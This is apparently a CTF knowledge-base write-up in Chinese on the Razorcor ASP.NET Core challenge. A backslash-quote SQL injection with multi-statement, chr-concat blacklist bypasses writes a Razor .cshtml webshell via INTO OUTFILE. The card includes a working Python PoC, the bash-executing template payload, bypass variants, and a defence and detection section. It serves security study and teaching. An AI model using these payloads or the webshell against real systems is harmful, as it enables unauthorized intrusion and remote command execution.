---
id: ctf-web-razorcor-login-sqli-multistatement-razor-template-rce
title: Razorcor（ASP.NET Core）登录 SQL 注入：反斜杠吞引号 + 多语句 replace/chr-concat/prepare 绕黑名单，secure_file_priv=/app 写 .cshtml 模板渲染 RCE
type: scenario
domain: ctf
path: ctf/web
technique: razorcor-login-sqli-multistatement-outfile-razor-template
tags:
- ctf
- web
- sqli
- aspnet-core
- razor
- mysql
- waf-bypass
- multistatement
- into-outfile
- template-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1030
  verified_at: '2026-12-10T06:22:25+08:00'
  notes: 已对照原文核对：黑名单列表、反斜杠吞引号原理、MySqlCommand 多语句、replace/chr-concat/prepare+unhex 绕过滤、secure_file_priv=/app、View(inform) 渲染 shell.cshtml 链均与原文一致；3 图确认 MariaDB 10.5.28、userlist 无 dartroot、secure_file_priv=/app/、终局回显 flag{123123}。PoC 为原文 EXP 简化版，未实机运行
url: /docs/ctf/web/ctf-web-razorcor-login-sqli-multistatement-razor-template-rce/
draft: false
kb_aliases:
- Razorcor Writeup
- ASP.NET Core Razor 模板 RCE
- 反斜杠吞引号登录注入
- 多语句 replace into 绕 insert 黑名单
- chr concat 绕 0x 与引号过滤
- secure_file_priv 写 cshtml
---

## 一句话结论

Razorcor（ASP.NET Core + MariaDB）登录 SQL 为字符串拼接 `username='<u>'and password='<p>'`，黑名单封了 `select/insert/or/and/--/'/"/0x/case` 等；用反斜杠 `\` 把 username 后的闭合引号转义、使 password 变成 SQL 表达式，借 `MySqlCommand` 默认多语句能力：先 `;replace into userlist values(chr(..),chr(..));#` 插入 `dartroot` 用户，再 `;prepare exp from <chr(concat)>;execute exp;#` 执行 `select unhex("<hex>") into outfile "/app/Views/Home/shell.cshtml"` 写入 Razor 模板；登录 dartroot 后访问 `?inform=shell&cmd=...` 即模板渲染执行命令。

## 原理

- **拼接与黑名单**：登录 SQL `select username from userlist where username='"+username+"'and password='"+password+"'";`；`IsSqlInjection` 对小写输入逐关键词 `Regex.IsMatch`，黑名单含 `select/insert/update/delete/alter/benchmark/or/and/--/'/"/\*/\*/set/0x/do/case/when`。黑名单是唯一防线，未参数化。
- **反斜杠吞引号**：username 提交单个 `\`，拼接结果 `username='\'and password='...'`——`\'` 被 MySQL 当作转义单引号，字符串延续并吞掉 `and password=`，password 位置的内容成为 SQL 表达式；`\` 不在黑名单。（与经典登录框"反斜杠逃逸单引号"同一原语。）
- **多语句**：MySqlConnector 的 `MySqlCommand.CommandText` 支持批处理，`;` 分隔多条语句（连接串未显式禁用批量）。`;` 与 `#` 均不在黑名单，`#` 注释掉原 SQL 尾部。
- **关键词/引号规避**：
  - `insert` 被禁 → 用 `replace into userlist values(...)`（MySQL 的 REPLACE 语义可插入新行）；
  - 所有字符串（含表列名、密码、SQL 语句本体）用 `chr(N)` 拼接（`concat(chr(...),...)`）生成——输入里不出现单/双引号、不出现被禁的关键词字面量；
  - `0x` 被禁 → 不用十六进制字面量，改用 `chr()`；写文件内容用 `unhex("<hex>")`，其参数同样由 `chr()` 表达式拼成；
  - `select` 被禁 → 把整条 `select ... into outfile ...` 作为字符串用 `prepare ... from <expr>` 定义再 `execute`，输入中不出现 select 字面量。
- **写模板**：数据库容器 `secure_file_priv=/app`（镜像内 MariaDB 10.5），`into outfile "/app/Views/Home/shell.cshtml"` 把 Razor 模板写入 Web 应用的 Views 目录（文件名/路径由 `chr()` 拼出）。
- **模板渲染**：`Index(string inform)` 从 Session 取 Username，必须等于 `dartroot` 才 `return View(inform)`；`inform` 直接作为视图名——`?inform=shell` 渲染刚写入的 `shell.cshtml`，模板内 `Context.Request.Query["cmd"]` + `Process.Start("/bin/bash","-c "+cmd)` 回显命令输出。
- **闭环**：不存在的 dartroot 用户由注入自行创建，登录后触发视图渲染，RCE 拿 flag。

## 触发条件

- ASP.NET Core 应用使用 `MySqlCommand` 字符串拼接做登录查询（未参数化）；
- 黑名单按关键词匹配但漏掉 `\`、`;`、`#`、`replace`、`prepare`、`execute`、`chr`、`concat`（本文黑名单即如此）；
- MySqlConnector 允许一次 CommandText 多条语句；
- MySQL/MariaDB 的 `secure_file_priv` 指向 Web 应用可解析目录（本例 `/app`），且应用以可控视图名渲染 Razor 模板；
- 攻击者可访问登录接口与渲染路由。

## 利用步骤

1. 确认登录拼接与黑名单：`username=\`、`password=;select 1;#` 观察被拦关键词回显（`IsSqlInjection` 会打印命中的关键词）。
2. 注入插入用户：password 提交 `;replace into userlist values (chr(100),chr(97),...),(...);#`（dartroot/123 全用 chr 拼接），绕开 `insert`/引号黑名单。
3. 注入写模板：password 提交 `;prepare exp from <chr(concat)>;execute exp;#`，其中 chr 串拼出的语句为 `select unhex("<shell-hex>") into outfile "/app/Views/Home/shell.cshtml"`；shell 为 Razor 模板（读取 `cmd` 参数，`Process.Start` 执行并输出）。
4. 用 `dartroot/123` 正常登录，Session Username 满足渲染条件。
5. 访问 `/?inform=shell&cmd="cat /flag"`，模板渲染执行命令并回显。

## PoC

```python
import urllib.parse, requests, html

def strtochr(s):                      # 任意字符串 → chr() 拼接，规避引号/关键词/0x
    return "concat(" + ",".join(f"chr({ord(c)})" for c in s) + ")"

s = requests.Session(); target = "http://127.0.0.1"
# 1) 插入 dartroot 用户（replace 绕 insert、chr 绕引号）
s.post(target + "/Home/Login", data={
    "username": "\\",
    "password": f";replace into userlist values ({strtochr('dartroot')}, {strtochr('123')});#",
})
# 2) 写 Razor 模板（prepare/execute 绕 select、unhex 还原内容到 /app/Views）
shell = '@{var cmd = Context.Request.Query["cmd"]; var p = new System.Diagnostics.Process(); p.StartInfo.FileName = "/bin/bash"; p.StartInfo.Arguments = $"-c {cmd}"; p.StartInfo.RedirectStandardOutput = true; p.StartInfo.UseShellExecute = false; p.Start(); var o = p.StandardOutput.ReadToEnd(); p.WaitForExit();}<pre>@o</pre>'
stmt = f'select unhex("{shell.encode().hex()}") into outfile "/app/Views/Home/shell.cshtml"'
s.post(target + "/Home/Login", data={
    "username": "\\",
    "password": f";prepare exp from {strtochr(stmt)};execute exp;#",
})
# 3) 登录并渲染
s.post(target + "/Home/Login", data={"username": "dartroot", "password": "123"})
r = s.get(target + '/?inform=shell&cmd="cat /flag"').text
print(html.unescape(r[r.index("<pre>")+5:r.index("</pre>")]))
```

## 变体与关联

- 入口原语："反斜杠逃逸单引号"登录注入的盲注/数据外带形态见 web-generic-sqli-regexp-like-prefix-blind-backslash-escape-hex-login（同为 `username=admin\` 吞掉 `and password=`，但其终点是 regexp 盲注；本卡终点是多语句写文件 + 模板渲染 RCE，环境/载荷/终局均不同）。
- 终点原语：SQL `INTO OUTFILE` 写 Web 可解析文件 → RCE 的另一 CTF 案例见 ctf-web-svg-xxe-history-source-sqli-outfile-shell（PHP/php -S 场景）；本卡是 ASP.NET Core Razor 模板（.cshtml 由框架编译渲染，不需要脚本引擎直接解析）。
- 变体：若 `replace`/`prepare` 也被禁，可换 `update` 多语句、`rename table`、存储过程或 `handler`；若 `secure_file_priv` 为空可写任意路径；若模板名不可控但 Views 目录可写，仍可通过写已有视图名覆盖（如 Index.cshtml）触发。
- 防御对照：黑名单是薄弱防线，任何遗漏（`\`、`;`、`chr`）都足以击穿。

## 检测与防御

- 修复：登录及各 SQL 全部参数化（`MySqlParameter`），禁止字符串拼接；关闭连接串的多语句批处理（如 MySqlConnector 的 `AllowBatch=false` / 服务端限制）。
- 数据库：`secure_file_priv` 置空或指向无关目录，数据库账号最小权限（禁止 FILE 权限）。
- 应用：Razor 视图名白名单/枚举校验，禁止用户输入直接作为 View 名；模板目录不可写。
- 检测：登录参数中出现 `\` 结尾、`;` 多语句、`chr(`/`concat(`/`prepare`/`execute`/`replace into` 组合；数据库日志出现 `into outfile` 或 Views 目录新增 .cshtml；WAF 规则不应只匹配 select/insert 等单词。
